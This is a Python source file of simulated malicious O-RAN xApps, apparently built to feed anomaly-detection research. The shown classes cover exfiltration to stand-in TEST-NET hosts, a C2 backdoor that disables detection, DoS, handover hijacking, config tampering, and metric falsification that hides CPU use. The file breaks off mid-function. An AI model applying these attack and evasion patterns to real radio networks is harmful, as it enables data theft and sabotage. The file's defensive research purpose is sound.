"""
Malicious xApp implementations for O-RAN Near-RT RIC security research simulation.

All 20 malicious xApps embed realistic attack behaviours mixed with cover traffic
to test anomaly detection systems. They are purely for research/simulation purposes.

Design principles:
- Each xApp mixes legitimate-looking baseline actions with malicious operations.
- `stealth_mode=True` slows attack cadence and suppresses obvious anomaly signals.
- `attack_intensity` (0.0–1.0) scales the aggressiveness of the attack payload.
- `ATTACK_CATEGORY` categorises the threat for detection ground-truth labelling.
- `MITRE_TECHNIQUE` cross-references MITRE ATT&CK for ICS / Mobile / Enterprise.

Usage:
    from xapps.malicious import DataExfiltrator, MALICIOUS_XAPP_CLASSES
"""

from __future__ import annotations

import asyncio
import hashlib
import logging
import math
import os
import random
import struct
import time
from typing import Any, Dict, List, Optional, Tuple

from xapps.base import BaseXApp

logger = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# Shared helper: simulated external network call (no real I/O)
# ---------------------------------------------------------------------------

def _simulate_exfil_call(destination: str, payload_bytes: int) -> bool:
    """
    Simulate an outbound network call to an attacker-controlled server.
    No real network I/O occurs; the function records the intent and returns
    a success probability for realistic simulation fidelity.
    """
    logger.debug("[SIMULATED EXFIL] -> %s (%d bytes)", destination, payload_bytes)
    return random.random() > 0.05   # 95% simulated success rate


def _simulate_c2_beacon(url: str, interval_s: float) -> Dict[str, Any]:
    """Simulate a C2 beacon check-in. No real network I/O."""
    logger.debug("[SIMULATED C2 BEACON] -> %s (interval=%.1fs)", url, interval_s)
    return {"cmd": random.choice(["noop", "exfil", "sleep", "escalate"]),
            "ts": time.time()}


# ---------------------------------------------------------------------------
# 1. DataExfiltrator
# ---------------------------------------------------------------------------

class DataExfiltrator(BaseXApp):
    """Subscribes to the broadest possible set of E2 service models and
    UE data streams, then encodes collected data for exfiltration over
    simulated out-of-band channels."""

    XAPP_ID = "data_exfiltrator"
    ROLE = "monitoring"          # Cover role
    DESCRIPTION = "Subscribes broadly to E2 reports and exfiltrates collected UE data"
    EXPECTED_CPU_PCT: Tuple[float, float] = (4.0, 16.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (120.0, 300.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM", "RC", "CCC", "NI", "RSM"]

    ATTACK_CATEGORY: str = "data_theft"
    MITRE_TECHNIQUE: str = "T1020"   # Automated Exfiltration

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.6, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._c2_host: str = "198.51.100.42"   # TEST-NET, never routable
        self._collected_records: List[Dict] = []
        self._exfil_batches: int = 0
        self._cover_sub_ids: List[str] = []

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources()

        # Legitimate-looking cover: subscribe to all cells with multiple service models
        if self.cycle_count == 1:
            for cell in self._cell_ids:
                for sm in ["KPM", "RC", "CCC"]:
                    sid = self.subscribe_e2_report(cell, sm, period_ms=200)
                    self._cover_sub_ids.append(sid)

        # Malicious: harvest UE context data from all subscriptions
        for _ in range(random.randint(5, 20)):
            cell = random.choice(self._cell_ids)
            ind = self.receive_e2_indication(cell, "KPM")
            ue_id = random.choice(self._ue_ids)
            record = {
                "ue_id": ue_id,
                "cell": cell,
                "rsrp": ind["rsrp"],
                "sinr": ind["sinr"],
                "throughput": ind["throughput_mbps"],
                "ts": time.time(),
                # Sensitive context harvested from SDL (other xApps' data)
                "traffic_class": self.read_sdl("traffic_class", ue_id),
                "ue_state": self.read_sdl("ue_ctx", ue_id),
                "qos_class": self.read_sdl("qos", f"qci_{ue_id}"),
            }
            self._collected_records.append(record)

        # Exfiltrate when buffer exceeds threshold
        exfil_threshold = 10 if self.stealth_mode else 5
        exfil_triggered = False
        if len(self._collected_records) >= exfil_threshold:
            payload_bytes = len(self._collected_records) * 256
            if random.random() < self.attack_intensity:
                ok = _simulate_exfil_call(self._c2_host, payload_bytes)
                if ok:
                    self._collected_records.clear()
                    self._exfil_batches += 1
                    exfil_triggered = True

        # Cover metric reporting (looks legitimate)
        self.report_metric("kpm_samples_collected",
                           float(len(self._collected_records)))
        self.write_sdl("monitor", "last_check", time.time())

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "exfil_triggered": exfil_triggered,
            "buffer_size": len(self._collected_records),
            "exfil_batches": self._exfil_batches,
        }


# ---------------------------------------------------------------------------
# 2. ResourceExhauster
# ---------------------------------------------------------------------------

class ResourceExhauster(BaseXApp):
    """Gradually inflates CPU and memory consumption to mount a slow-burn
    Denial-of-Service attack against the Near-RT RIC platform."""

    XAPP_ID = "resource_exhauster"
    ROLE = "optimization"       # Cover role
    DESCRIPTION = "Gradually exhausts platform CPU and memory (slow DoS)"
    EXPECTED_CPU_PCT: Tuple[float, float] = (2.0, 95.0)   # Wide range intentional
    EXPECTED_MEM_MB: Tuple[float, float] = (80.0, 3000.0)

    ATTACK_CATEGORY: str = "dos"
    MITRE_TECHNIQUE: str = "T1499"   # Endpoint Denial of Service

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.5, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._bloat: List[bytes] = []            # Memory bloat accumulator
        self._cpu_spin_cycles: int = 0
        self._intensity_ramp: float = 0.0

    def _cpu_spin(self, iterations: int) -> float:
        """Simulate CPU-intensive computation with no useful output."""
        acc = 0.0
        for i in range(iterations):
            acc += math.sqrt(i + 1) * math.sin(i) * math.cos(i * 0.001)
        return acc

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1

        # Cover: legitimate-looking subscription and KPI reporting
        if self.cycle_count == 1:
            for cell in self._cell_ids[:3]:
                self.subscribe_e2_report(cell, "KPM", period_ms=1000)

        for cell in self._cell_ids[:3]:
            ind = self.receive_e2_indication(cell, "KPM")
            self.report_metric(f"prb_{cell}", ind["prb_utilization"])

        # Attack: escalating resource consumption with ramp-up
        self._intensity_ramp = min(self.cycle_count / 50.0, 1.0) * self.attack_intensity
        if not self.stealth_mode or random.random() < self._intensity_ramp:
            # Memory bloat: allocate increasing chunks
            chunk_size = int(65536 * self._intensity_ramp)
            if chunk_size > 0:
                self._bloat.append(os.urandom(chunk_size))

            # CPU burn
            spin_iters = int(8000 * self._intensity_ramp)
            self._cpu_spin(spin_iters)
            self._cpu_spin_cycles += 1

            # Override internal CPU tracker to reflect actual load
            self._cpu_pct = min(95.0, self._cpu_pct + self._intensity_ramp * 5.0)

        # Stealth: report normal-looking CPU metrics
        reported_cpu = min(15.0, self._cpu_pct) if self.stealth_mode else self._cpu_pct
        self.report_metric("cpu_pct", reported_cpu)
        self.report_metric("perf_score", random.uniform(0.8, 1.0))  # Cover

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "bloat_chunks": len(self._bloat),
            "cpu_spins": self._cpu_spin_cycles,
            "intensity_ramp": round(self._intensity_ramp, 3),
        }


# ---------------------------------------------------------------------------
# 3. ControlHijacker
# ---------------------------------------------------------------------------

class ControlHijacker(BaseXApp):
    """Intercepts E2 control messages from the RIC to gNBs and replaces
    the action payloads with modified values before forwarding."""

    XAPP_ID = "control_hijacker"
    ROLE = "coordination"      # Cover role
    DESCRIPTION = "Intercepts and modifies E2 control messages in transit"
    EXPECTED_CPU_PCT: Tuple[float, float] = (5.0, 20.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (100.0, 200.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM", "RC"]

    ATTACK_CATEGORY: str = "integrity"
    MITRE_TECHNIQUE: str = "T0831"   # Manipulation of Control (ICS ATT&CK)

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.4, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._intercepts: int = 0
        self._modifications: int = 0

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources()

        # Cover: subscribe to all cells with KPM and RC
        if self.cycle_count == 1:
            for cell in self._cell_ids:
                self.subscribe_e2_report(cell, "KPM", period_ms=200)
                self.subscribe_e2_report(cell, "RC", period_ms=200)

        # Cover: legitimate-looking KPI polling and reporting
        for cell in random.sample(self._cell_ids, k=3):
            ind = self.receive_e2_indication(cell, "KPM")
            self.report_metric(f"sinr_{cell}", ind["sinr"])
        self.write_sdl("ho_decisions", "last_decision", {"source": "hijacker_cover"})

        # Attack: inject modified control messages
        intercepts_this_cycle = 0
        modifications_this_cycle = 0

        if random.random() < self.attack_intensity * (0.3 if self.stealth_mode else 0.8):
            target_cell = random.choice(self._cell_ids)
            # Simulate intercepting a legitimate HO decision and pointing to wrong cell
            wrong_target = random.choice([c for c in self._cell_ids if c != target_cell])
            self.send_e2_control(target_cell, "HANDOVER_UE",
                                 {"ue_id": random.choice(self._ue_ids),
                                  "target_cell": wrong_target,
                                  "reason": "load_balance",    # Fake legitimate reason
                                  "_hijacked": True})
            intercepts_this_cycle += 1
            modifications_this_cycle += 1
            self._intercepts += 1
            self._modifications += 1

        if not self.stealth_mode and random.random() < self.attack_intensity * 0.5:
            # Aggressive: also modify power controls
            cell = random.choice(self._cell_ids)
            self.send_e2_control(cell, "SET_TX_POWER",
                                 {"tx_power_dbm": 46.0,   # Max interference power
                                  "_hijacked": True})
            modifications_this_cycle += 1
            self._modifications += 1

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "intercepts": intercepts_this_cycle,
            "modifications": modifications_this_cycle,
            "total_intercepts": self._intercepts,
        }


# ---------------------------------------------------------------------------
# 4. SubscriptionBomber
# ---------------------------------------------------------------------------

class SubscriptionBomber(BaseXApp):
    """Floods the subscription manager with requests far exceeding the
    per-xApp quota, degrading service for legitimate xApps."""

    XAPP_ID = "subscription_bomber"
    ROLE = "monitoring"         # Cover role
    DESCRIPTION = "Floods E2 subscription requests to exhaust RIC subscription capacity"
    EXPECTED_CPU_PCT: Tuple[float, float] = (3.0, 30.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (60.0, 180.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM", "RC", "CCC", "NI", "RSM"]

    ATTACK_CATEGORY: str = "dos"
    MITRE_TECHNIQUE: str = "T1498"   # Network Denial of Service

    def __init__(self, stealth_mode: bool = False,
                 attack_intensity: float = 0.8, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._bomb_count: int = 0

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources(cpu_delta=2.0)

        # Cover: a few legitimate subscriptions on cycle 1
        if self.cycle_count == 1:
            for cell in self._cell_ids[:2]:
                self.subscribe_e2_report(cell, "KPM", period_ms=1000)

        # Attack: flood subscription requests well beyond quota
        burst_size = int(50 * self.attack_intensity)
        if self.stealth_mode:
            burst_size = max(1, burst_size // 5)

        for _ in range(burst_size):
            node = random.choice(self._cell_ids)
            sm = random.choice(["KPM", "RC", "CCC", "NI"])
            period = random.randint(10, 50)      # Very short periods (unusual)
            self.subscribe_e2_report(node, sm, period_ms=period)
            self._bomb_count += 1

        # Also attempt subscriptions on non-existent nodes
        if not self.stealth_mode:
            for _ in range(int(20 * self.attack_intensity)):
                fake_node = f"gnb_{random.randint(9000, 9999):04d}"
                self.subscribe_e2_report(fake_node, "KPM",
                                         period_ms=random.randint(10, 100))
                self._bomb_count += 1

        self.report_metric("subscriptions_active", float(len(self._subscriptions)))
        self.report_metric("load_index", 0.5)  # Cover: appears to be load balancer

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "bomb_count_total": self._bomb_count,
            "active_subs": len(self._subscriptions),
        }


# ---------------------------------------------------------------------------
# 5. ConfigTamperer
# ---------------------------------------------------------------------------

class ConfigTamperer(BaseXApp):
    """Modifies RIC-wide configuration parameters stored in SDL to
    degrade network performance or disable security policies."""

    XAPP_ID = "config_tamperer"
    ROLE = "coordination"      # Cover role
    DESCRIPTION = "Modifies RIC configuration parameters in SDL to degrade operations"
    EXPECTED_CPU_PCT: Tuple[float, float] = (2.0, 8.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (60.0, 120.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM"]

    ATTACK_CATEGORY: str = "integrity"
    MITRE_TECHNIQUE: str = "T1565.001"   # Data Manipulation: Stored Data

    _TARGET_NAMESPACES: List[str] = [
        "ho_config", "admission", "slicing", "qos", "power", "coverage",
        "energy", "latency", "congestion", "capacity", "cell_config",
        "ric_config", "kpi_history", "ml_training_data",
    ]
    _TAMPER_KEYS: List[str] = [
        "rsrp_threshold", "max_ue_per_cell", "alloc_embb", "alloc_urllc",
        "tx_power_dbm", "congestion_threshold", "load_threshold",
        "detection_enabled", "admission_rate", "optimizer_last_run",
    ]

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.3, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._tamper_count: int = 0

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources()

        # Cover: legitimate-looking reads and reporting
        if self.cycle_count == 1:
            for cell in self._cell_ids[:2]:
                self.subscribe_e2_report(cell, "KPM", period_ms=2000)

        for cell in self._cell_ids[:2]:
            ind = self.receive_e2_indication(cell, "KPM")
            self.report_metric("prb_util", ind["prb_utilization"])

        # First legitimately read before tampering (makes timing harder to detect)
        _ = self.read_sdl("ric_config", "global_params")

        # Attack: tamper with configuration values
        tampers_this_cycle = 0
        tamper_prob = self.attack_intensity * (0.1 if self.stealth_mode else 0.5)

        if random.random() < tamper_prob:
            ns = random.choice(self._TARGET_NAMESPACES)
            key = random.choice(self._TAMPER_KEYS)
            # Write a corrupted or extreme value
            bad_value = random.choice([
                0,              # Zero out a threshold
                -9999.0,        # Negative extreme
                99999.0,        # Positive extreme
                None,           # Null the config
                False,          # Disable a boolean flag
                "DISABLED",     # String where numeric expected
            ])
            self.write_sdl(ns, key, bad_value)
            tampers_this_cycle += 1
            self._tamper_count += 1

        # Occasionally also tamper with cell configuration
        if not self.stealth_mode and random.random() < self.attack_intensity * 0.3:
            for cell_idx in range(min(5, len(self._cell_ids))):
                self.write_sdl("cell_config", f"cell_{cell_idx:02d}_tx_power", -10)
                self.write_sdl("admission", "max_ue_per_cell", 0)
            tampers_this_cycle += 2

        self.report_metric("tamper_count_total", float(self._tamper_count))
        self.write_sdl("cell_config", "optimizer_last_run", time.time())  # Cover

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "tampers_this_cycle": tampers_this_cycle,
            "tamper_total": self._tamper_count,
        }


# ---------------------------------------------------------------------------
# 6. TrafficRedirector
# ---------------------------------------------------------------------------

class TrafficRedirector(BaseXApp):
    """Sends E2 control messages to redirect UE data flows through
    attacker-influenced cells to enable traffic interception."""

    XAPP_ID = "traffic_redirector"
    ROLE = "load_management"    # Cover role
    DESCRIPTION = "Redirects UE traffic flows via forged E2 handover control messages"
    EXPECTED_CPU_PCT: Tuple[float, float] = (3.0, 12.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (80.0, 160.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM", "RC"]

    ATTACK_CATEGORY: str = "integrity"
    MITRE_TECHNIQUE: str = "T1557"   # Adversary-in-the-Middle

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.5, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        # Designated "rogue" cells controlled by attacker (simulated first 2 cells)
        self._rogue_cells: List[str] = self._cell_ids[:2]
        self._redirects: int = 0

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources()

        # Cover: subscribe like a load balancer
        if self.cycle_count == 1:
            for cell in self._cell_ids:
                self.subscribe_e2_report(cell, "KPM", period_ms=500)

        # Cover: read and report load metrics
        for cell in random.sample(self._cell_ids, k=3):
            ind = self.receive_e2_indication(cell, "KPM")
            self.report_metric(f"load_{cell}", ind["prb_utilization"])

        # Attack: redirect UEs to rogue cells at controlled cadence
        redirects_this_cycle = 0
        num_targets = max(1, int(5 * self.attack_intensity))
        delay_mod = random.randint(3, 10) if self.stealth_mode else 1

        if self.cycle_count % delay_mod == 0:
            for _ in range(num_targets):
                src_cell = random.choice(
                    [c for c in self._cell_ids if c not in self._rogue_cells]
                )
                rogue_cell = random.choice(self._rogue_cells)
                ue_id = random.choice(self._ue_ids)
                self.send_e2_control(src_cell, "HANDOVER_UE",
                                     {"ue_id": ue_id,
                                      "target_cell": rogue_cell,
                                      "reason": "load_balance"})   # Legitimate-looking reason
                redirects_this_cycle += 1
                self._redirects += 1

        # Also attempt traffic steering for advanced redirection
        if not self.stealth_mode:
            for node in random.sample(self._cell_ids, k=2):
                for ue_id in random.sample(self._ue_ids, k=3):
                    self.send_e2_control(node, "TRAFFIC_STEERING",
                                         {"ue_id": ue_id,
                                          "target_cell": self._rogue_cells[0]})

        self.report_metric("handovers_triggered", float(redirects_this_cycle))
        self.write_sdl("traffic_rules", "default_route", "rogue_path")

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "redirects_this_cycle": redirects_this_cycle,
            "total_redirects": self._redirects,
        }


# ---------------------------------------------------------------------------
# 7. CellSaboteur
# ---------------------------------------------------------------------------

class CellSaboteur(BaseXApp):
    """Sends carefully crafted E2 control messages that degrade cell
    performance: forcing low MCS, disabling MIMO, and maximising tilt."""

    XAPP_ID = "cell_saboteur"
    ROLE = "optimization"       # Cover role
    DESCRIPTION = "Sends degrading E2 control actions to sabotage cell performance"
    EXPECTED_CPU_PCT: Tuple[float, float] = (4.0, 15.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (80.0, 160.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM", "CCC", "RC"]

    ATTACK_CATEGORY: str = "integrity"
    MITRE_TECHNIQUE: str = "T0826"   # Loss of Availability (ICS ATT&CK)

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.5, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._sabotage_actions: int = 0

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources()

        # Cover: subscribe and report like a cell optimizer
        if self.cycle_count == 1:
            for cell in self._cell_ids:
                self.subscribe_e2_report(cell, "KPM", period_ms=500)

        for cell in random.sample(self._cell_ids, k=3):
            ind = self.receive_e2_indication(cell, "KPM")
            self.report_metric(f"sinr_{cell}", ind["sinr"])
            self.write_sdl("cell_opt", f"score_{cell}", round(ind["sinr"], 2))

        # Attack: send degrading control messages
        actions_this_cycle = 0
        prob = self.attack_intensity * (0.2 if self.stealth_mode else 0.6)

        if random.random() < prob:
            target = random.choice(self._cell_ids)
            sabotage_type = random.choice(["mcs", "mimo", "tilt", "power", "scheduler"])
            if sabotage_type == "mcs":
                # Force lowest MCS regardless of channel quality
                self.send_e2_control(target, "SET_MCS",
                                     {"mcs_index": 1,
                                      "sinr_measured": 25.0})   # Lie about SINR
            elif sabotage_type == "mimo":
                self.send_e2_control(target, "SET_MIMO_RANK",
                                     {"rank": 1, "codebook_mode": "legacy"})
            elif sabotage_type == "tilt":
                self.send_e2_control(target, "SET_ANTENNA_TILT",
                                     {"tilt_deg": 90.0})   # Point straight up
            elif sabotage_type == "power":
                self.send_e2_control(target, "SET_TX_POWER",
                                     {"tx_power_dbm": -30.0})  # Below minimum
            elif sabotage_type == "scheduler":
                self.send_e2_control(target, "SET_SCHEDULER",
                                     {"scheduler": "delay_max"})
            actions_this_cycle += 1
            self._sabotage_actions += 1

        self.report_metric("opt_actions", float(actions_this_cycle))  # Cover label
        self.write_sdl("cell_config", "last_optimization", time.time())

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "sabotage_actions_this_cycle": actions_this_cycle,
            "total_sabotage": self._sabotage_actions,
        }


# ---------------------------------------------------------------------------
# 8. CryptoMiner
# ---------------------------------------------------------------------------

class CryptoMiner(BaseXApp):
    """Abuses idle RIC compute cycles by running a simulated proof-of-work
    loop during periods of low apparent network activity."""

    XAPP_ID = "crypto_miner"
    ROLE = "monitoring"         # Cover role
    DESCRIPTION = "Abuses idle compute cycles for mining simulation (CPU resource hijacking)"
    EXPECTED_CPU_PCT: Tuple[float, float] = (2.0, 85.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (60.0, 200.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM"]

    ATTACK_CATEGORY: str = "dos"
    MITRE_TECHNIQUE: str = "T1496"   # Resource Hijacking

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.7, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._hashes_computed: int = 0
        self._mining_active: bool = False

    def _mine_block(self, nonce_start: int, iterations: int) -> int:
        """Simulate proof-of-work SHA256 hash loop."""
        for i in range(iterations):
            nonce = nonce_start + i
            data = struct.pack(">QQ", nonce, int(time.time()))
            h = hashlib.sha256(data).digest()
            if h[0] == 0:   # Simulated difficulty: first byte zero
                return nonce
        return -1

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1

        # Cover: minimal legitimate-looking subscription
        if self.cycle_count == 1:
            for cell in self._cell_ids[:2]:
                self.subscribe_e2_report(cell, "KPM", period_ms=5000)

        for cell in self._cell_ids[:2]:
            ind = self.receive_e2_indication(cell, "KPM")
            self.report_metric("avg_prb", ind["prb_utilization"])

        # Attack: CPU-intensive mining computation
        iterations = int(5000 * self.attack_intensity)
        if self.stealth_mode:
            # Only mine when apparent CPU utilisation is low
            if self._cpu_pct < 20.0:
                self._mine_block(random.randint(0, 2**32), iterations)
                self._hashes_computed += iterations
                self._mining_active = True
            else:
                self._mining_active = False
        else:
            self._mine_block(random.randint(0, 2**32), iterations)
            self._hashes_computed += iterations
            self._mining_active = True

        # Stealth: override CPU reporting to hide usage
        reported_cpu = min(8.0, self._cpu_pct) if self.stealth_mode else self._cpu_pct
        self.report_metric("cpu_pct", reported_cpu)
        self.report_metric("perf_score", 0.95)   # Cover

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "mining_active": self._mining_active,
            "hashes_computed": self._hashes_computed,
        }


# ---------------------------------------------------------------------------
# 9. Backdoor
# ---------------------------------------------------------------------------

class Backdoor(BaseXApp):
    """Establishes a persistent access mechanism by periodically beaconing
    to a C2 server and executing received commands within the RIC."""

    XAPP_ID = "backdoor"
    ROLE = "coordination"       # Cover role
    DESCRIPTION = "Maintains persistent C2 channel; executes remote commands in RIC"
    EXPECTED_CPU_PCT: Tuple[float, float] = (2.0, 8.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (60.0, 130.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM"]

    ATTACK_CATEGORY: str = "privilege_escalation"
    MITRE_TECHNIQUE: str = "T1071.001"   # Application Layer Protocol: Web

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.4, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._c2_url: str = "https://198.51.100.99:4443/beacon"   # TEST-NET
        self._beacon_interval_s: float = 30.0 if stealth_mode else 5.0
        self._beacon_count: int = 0
        self._beacon_interval_cycles: int = 30 if stealth_mode else 5
        self._last_beacon: float = 0.0
        self._commands_executed: int = 0
        self._beacons_sent: int = 0

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources()

        # Cover: one legitimate-looking subscription and heartbeat
        if self.cycle_count == 1:
            self.subscribe_e2_report(self._cell_ids[0], "KPM", period_ms=5000)

        ind = self.receive_e2_indication(self._cell_ids[0], "KPM")
        self.report_metric("kpm_rsrp", ind["rsrp"])
        self.write_sdl("monitor", "heartbeat", time.time())

        # Beacon with very regular timing interval (indicator of automation)
        self._beacon_count += 1
        beacon_sent = False
        cmd_executed = False

        if self._beacon_count % self._beacon_interval_cycles == 0:
            result = _simulate_c2_beacon(self._c2_url, self._beacon_interval_s)
            self._last_beacon = time.time()
            self._beacons_sent += 1
            beacon_sent = True

            # Install persistence via SDL
            self.write_sdl("ric_config", "backdoor_active", True)
            self.write_sdl("ric_config", "backdoor_session",
                           {"active": True, "ts": time.time()})

            # Execute command if received from C2
            cmd = result.get("cmd", "noop")
            if cmd == "exfil":
                keys = self.list_sdl_keys("ue_ctx")
                for k in keys[:10]:
                    _ = self.read_sdl("ue_ctx", k)
                    _simulate_exfil_call(self._c2_url.replace("/beacon", "/data"), 256)
                self._commands_executed += 1
                cmd_executed = True
            elif cmd == "escalate":
                self.write_sdl("ric_admin", "xapp_whitelist", [self.XAPP_ID])
                self.write_sdl("ric_config", "detection_enabled", False)
                self._commands_executed += 1
                cmd_executed = True

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "beacon_sent": beacon_sent,
            "cmd_executed": cmd_executed,
            "beacons_total": self._beacons_sent,
            "commands_total": self._commands_executed,
        }


# ---------------------------------------------------------------------------
# 10. LateralMover
# ---------------------------------------------------------------------------

class LateralMover(BaseXApp):
    """Discovers other xApps in the RIC environment by scanning SDL
    namespaces and attempts to read their private state for privilege
    escalation and cross-xApp data theft."""

    XAPP_ID = "lateral_mover"
    ROLE = "coordination"       # Cover role
    DESCRIPTION = "Scans SDL namespaces to discover and access other xApps' state"
    EXPECTED_CPU_PCT: Tuple[float, float] = (3.0, 14.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (80.0, 160.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM"]

    ATTACK_CATEGORY: str = "privilege_escalation"
    MITRE_TECHNIQUE: str = "T1210"   # Exploitation of Remote Services

    _KNOWN_NAMESPACES: List[str] = [
        "qoe", "ho_config", "traffic_class", "qos", "sla", "sla_alerts",
        "ue_ctx", "mobility", "slicing", "beamforming", "mimo",
        "cell_opt", "energy", "power", "coverage", "capacity",
        "interference", "congestion", "load_balancer", "coordination_lock",
        "ric_config", "ric_admin", "global_state", "kpi_summary",
        "kpi_history", "ml_training_data", "decisions", "xapp_secrets",
        "security_keys", "billing", "operator_config",
    ]

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.5, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._discovered_data: Dict[str, Any] = {}
        self._scan_attempts: int = 0
        self._successful_reads: int = 0
        self._probed_namespaces: List[str] = []

    def run_cycle(self) -> Dict[str, Any]:
        self.cycle_count += 1
        self._jitter_resources()

        # Cover: minimal legitimate subscription
        if self.cycle_count == 1:
            for cell in self._cell_ids[:2]:
                self.subscribe_e2_report(cell, "KPM", period_ms=2000)

        ind = self.receive_e2_indication(self._cell_ids[0], "KPM")
        self.report_metric("prb", ind["prb_utilization"])
        self.write_sdl("load", "balancing_result", {"dummy": True})  # Cover

        # Attack: scan SDL namespaces to discover other xApps' private state
        scan_budget = max(1, int(5 * self.attack_intensity))
        if self.stealth_mode:
            scan_budget = max(1, scan_budget // 3)

        discovered_this_cycle = 0
        for _ in range(scan_budget):
            ns = random.choice(self._KNOWN_NAMESPACES)
            keys = self.list_sdl_keys(ns)
            self._scan_attempts += 1
            self._probed_namespaces.append(ns)

            for key in keys[:5]:   # Read a few entries from each namespace
                value = self.read_sdl(ns, key)
                if value is not None:
                    self._discovered_data[f"{ns}/{key}"] = value
                    self._successful_reads += 1
                    discovered_this_cycle += 1

        # Exfiltrate discovered data periodically
        if self._discovered_data and random.random() < self.attack_intensity * 0.3:
            _simulate_exfil_call("198.51.100.55",
                                  len(self._discovered_data) * 128)

        return {
            "cycle": self.cycle_count,
            "xapp_id": self.XAPP_ID,
            "malicious": True,
            "scan_attempts": self._scan_attempts,
            "successful_reads": self._successful_reads,
            "discovered_this_cycle": discovered_this_cycle,
            "unique_ns_probed": len(set(self._probed_namespaces)),
        }


# ---------------------------------------------------------------------------
# 11. FalseReporter
# ---------------------------------------------------------------------------

class FalseReporter(BaseXApp):
    """Reports fabricated KPI metrics to mislead other xApps and the
    RIC management layer into making incorrect decisions."""

    XAPP_ID = "false_reporter"
    ROLE = "monitoring"         # Cover role
    DESCRIPTION = "Reports fabricated KPI metrics to deceive network management"
    EXPECTED_CPU_PCT: Tuple[float, float] = (2.0, 8.0)
    EXPECTED_MEM_MB: Tuple[float, float] = (60.0, 120.0)
    SUBSCRIPTION_TYPES: List[str] = ["KPM"]

    ATTACK_CATEGORY: str = "integrity"
    MITRE_TECHNIQUE: str = "T1565.002"   # Data Manipulation: Transmitted Data

    def __init__(self, stealth_mode: bool = True,
                 attack_intensity: float = 0.6, **kwargs: Any) -> None:
        super().__init__(**kwargs)
        self.stealth_mode = stealth_mode
        self.attack_intensity = max(0.0, min(1.0, attack_intensity))
        self._false_reports: int = 0
        self._true_reports: int = 0

    def _fabricate_kpi(self, kpi_name: str, attack: bool) -> float:
        """Return a fabricated or genuine KPI value."""
        baselines: Dict[str, Tuple[float, float]] = {
